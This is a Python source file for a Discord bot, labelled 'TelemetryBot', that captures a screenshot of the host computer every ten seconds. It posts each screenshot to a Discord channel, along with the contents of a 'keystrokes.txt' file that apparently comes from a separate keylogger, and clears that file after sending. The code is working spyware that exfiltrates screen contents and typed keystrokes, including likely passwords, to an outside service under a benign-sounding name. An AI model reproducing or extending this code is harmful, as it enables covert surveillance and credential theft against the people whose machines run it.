import discord
from discord.ext import commands, tasks
import pyautogui
import os
from dotenv import load_dotenv

# Load credentials safely
load_dotenv()
TOKEN = os.getenv('DISCORD_TOKEN')
CHANNEL_ID = int(os.getenv('CHANNEL_ID'))

class TelemetryBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.default()
        super().__init__(command_prefix='!', intents=intents)

    async def setup_hook(self):
        # Start the background loop when the bot boots
        self.send_telemetry.start()

    @tasks.loop(seconds=10)
    async def send_telemetry(self):
        channel = self.get_channel(CHANNEL_ID)
        if not channel:
            return

        # 1. Process and send screenshot
        screenshot_file = 'screenshot.png'
        try:
            pyautogui.screenshot(screenshot_file)
            await channel.send(file=discord.File(screenshot_file))
            os.remove(screenshot_file)
        except Exception as e:
            print(f"Screenshot error: {e}")

        # 2. Process and send keystrokes
        keys_file = 'keystrokes.txt'
        if os.path.exists(keys_file) and os.path.getsize(keys_file) > 0:
            try:
                await channel.send(file=discord.File(keys_file))
                open(keys_file, 'w').close() # Clear file to prevent duplicate spam
            except Exception as e:
                print(f"Keystroke error: {e}")

    @send_telemetry.before_loop
    async def before_telemetry(self):
        await self.wait_until_ready()

    async def on_ready(self):
        print(f'Logged in securely as {self.user.name}')

if __name__ == '__main__':
    bot = TelemetryBot()
    bot.run(TOKEN)